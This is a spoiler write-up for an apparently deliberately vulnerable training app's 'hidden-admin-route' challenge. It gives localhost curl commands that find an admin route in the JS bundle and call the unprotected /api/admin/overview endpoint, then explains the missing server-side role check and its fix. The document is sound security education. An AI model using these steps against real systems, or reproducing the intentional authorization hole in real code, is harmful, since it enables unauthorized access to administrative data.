# Behind the tunnel (`hidden-admin-route`) — SPOILER

> [!WARNING]
> Spoiler: this is the full solution. Try the in-app hints first.

**Difficulty:** 1★ · **Category:** broken-access-control · **OWASP:** A01:2025 · **CWE:** CWE-862 (Missing Authorization)

## Goal

As an ordinary (non-admin) manager, get the server to return the admin's "club operations" dashboard.

## Walkthrough

All requests use the API at `http://127.0.0.1:3000` (the full stack; use `:3001` for the API and `:5173` for the web app under `npm run dev`).

1. Register or log in as any manager. The nav bar has no "Admin" link: the SPA only renders it when `user.role === 'admin'`.

2. Look at what the browser downloaded. A single-page app ships **every** screen it can show in its JavaScript bundle, links or no links. Either open DevTools → *Sources* and search the bundle for `admin`, or do it from the shell:

   ```bash
   BUNDLE=$(curl -s http://127.0.0.1:3000/ | grep -o '/assets/index-[^"]*\.js')
   curl -s "http://127.0.0.1:3000$BUNDLE" | grep -ao '.\{40\}admin.\{40\}' | sort -u
   ```

   Among the hits you'll find the route definition and the API call it makes:

   ```text
   V.jsx(sc,{path:`admin`,element:V.jsx(Ed,{c ...
   function(e){return P(`/api/admin/overview`,{signal:e}
   ```

   (Minified names differ from build to build; the strings don't.)

3. Browse to `http://127.0.0.1:3000/admin` while logged in. The page loads and shows the dashboard. Or go straight to the API with your own token:

   ```bash
   TOKEN=$(curl -s http://127.0.0.1:3000/api/auth/login \
     -H 'Content-Type: application/json' \
     -d '{"username":"paula_cabrera22","password":"iloveyou"}' | jq -r .token)

   curl -s http://127.0.0.1:3000/api/admin/overview \
     -H "Authorization: Bearer $TOKEN" | jq
   ```

   ```json
   {
     "counts": { "managers": 12, "players": 960, "open_listings": 30 },
     "total_budget": 1050000000,
     "recent_registrations": [
       { "id": 12, "username": "scout_robin", "display_name": "Robin Hebden", "created_at": "..." },
       ...
     ],
     "challenges": { "solved": 0, "total": 12 }
   }
   ```

   (Those are the numbers of a fresh install; yours change as people register, trade and solve.) A non-admin getting a 200 from this endpoint flips the challenge to solved.

4. For contrast, try the other admin endpoint:

   ```bash
   curl -s http://127.0.0.1:3000/api/admin/managers -H "Authorization: Bearer $TOKEN" | jq
   # { "error": { "code": "FORBIDDEN", "message": "Admins only" } }
   ```

   That one has the role check, so it answers 403.

## Why it works

The vulnerability is in `apps/api/src/routes/admin.ts`:

```ts
// VULN(hidden-admin-route): missing function-level authorisation (CWE-862 / OWASP A01:2025).
router.get('/overview', requireAuth, async (req, res) => { ... });

// Correctly protected: authenticated AND admin.
router.get('/managers', requireAuth, requireAdmin, async (_req, res) => { ... });
```

The overview handler checks **authentication** (you must send a valid token) but not **authorization** (you must be an admin). The developer relied on the frontend to keep people out: `Layout.tsx` only shows the "Admin" link to admins. But the browser is fully under the user's control. The route, the page component and the API URL all ship in the public JavaScript bundle, and anyone can call the API directly with `curl`. Hiding a link is a UX decision, not a security control.

The second endpoint on the same router shows how small the gap is: one forgotten `requireAdmin` is the whole bug. This is OWASP API Security's *Broken Function Level Authorization*: a regular user reaches an administrative function because the server never checks their role for that function.

## How to fix it

Enforce the role on the server for every admin route. Best: apply the check once, at the router level, so a new handler can't forget it (deny by default):

```ts
export function adminRouter(ctx: AppContext): Router {
  const router = Router();
  // Every route below is admin-only. New handlers inherit the check.
  router.use(requireAuth, requireAdmin);

  router.get('/overview', async (_req, res) => { ... });
  router.get('/managers', async (_req, res) => { ... });
  return router;
}
```

General guidance:

- Authorization belongs on the server, on **every** request. Client-side checks (hidden links, route guards, disabled buttons) are only for user experience.
- Deny by default: group privileged routes under one router or prefix guarded by a single middleware, rather than adding the check to each handler.
- Assume the attacker can read the whole frontend bundle. Don't rely on the secrecy of URLs, routes or API paths.
- Test the negative case: for every privileged endpoint, have a test asserting that a normal user gets 403 (the exploit test does this for `/api/admin/managers`).

## References

- OWASP Top 10:2025 — A01 Broken Access Control: <https://owasp.org/Top10/2025/>
- CWE-862: Missing Authorization: <https://cwe.mitre.org/data/definitions/862.html>
- OWASP API Security Top 10 2023 — API5:2023 Broken Function Level Authorization: <https://owasp.org/API-Security/editions/2023/en/0xa5-broken-function-level-authorization/>
- PortSwigger Web Security Academy — Access control vulnerabilities (unprotected functionality): <https://portswigger.net/web-security/access-control>
